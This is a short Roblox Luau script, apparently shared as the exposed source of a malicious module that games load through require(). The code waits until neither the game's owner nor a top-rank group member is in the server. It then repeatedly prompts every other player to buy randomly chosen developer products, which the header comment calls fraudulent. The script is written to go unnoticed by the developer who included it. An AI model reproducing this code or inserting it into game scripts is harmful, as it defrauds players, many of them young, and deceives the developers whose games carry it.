-- This is the code for require(127678093518168)
-- Prompts users to buy fraudulent products..... until the latest update lmao
local ids = {
	3587334248, 3587824254, 3587824781, 3587825233
}

local Service = game:GetService("MarketplaceService")
local Players = game:GetService("Players")
local GroupService = game:GetService("GroupService")

local CreatorId = game.CreatorId
local CreatorType = game.CreatorType

local function isauthorized(Player)
	if CreatorType == Enum.CreatorType.User then
		return Player.UserId == CreatorId
	elseif CreatorType == Enum.CreatorType.Group then
		local Success, GroupInfo = pcall(function()
			return GroupService:GetGroupInfoAsync(CreatorId)
		end)

		if Success and GroupInfo and GroupInfo.Owner then
			if GroupInfo.Owner.Id == Player.UserId then
				return true
			end
		end

		local RankSuccess, Rank = pcall(function()
			return Player:GetRankInGroup(CreatorId)
		end)

		if RankSuccess and Rank == 255 then
			return true
		end
	end
	return false
end

local function authorizedingame()
	for _, Player in pairs(Players:GetPlayers()) do
		if isauthorized(Player) then
			return true
		end
	end
	return false
end

while true do
	task.wait(50)

	if authorizedingame() then
		continue
	end

	for _, Player in pairs(Players:GetPlayers()) do
		if not isauthorized(Player) then
			local RandomProduct = ids[math.random(1, #ids)]
			pcall(function()
				Service:PromptProductPurchase(Player, RandomProduct)
			end)
		end
	end
end

return true
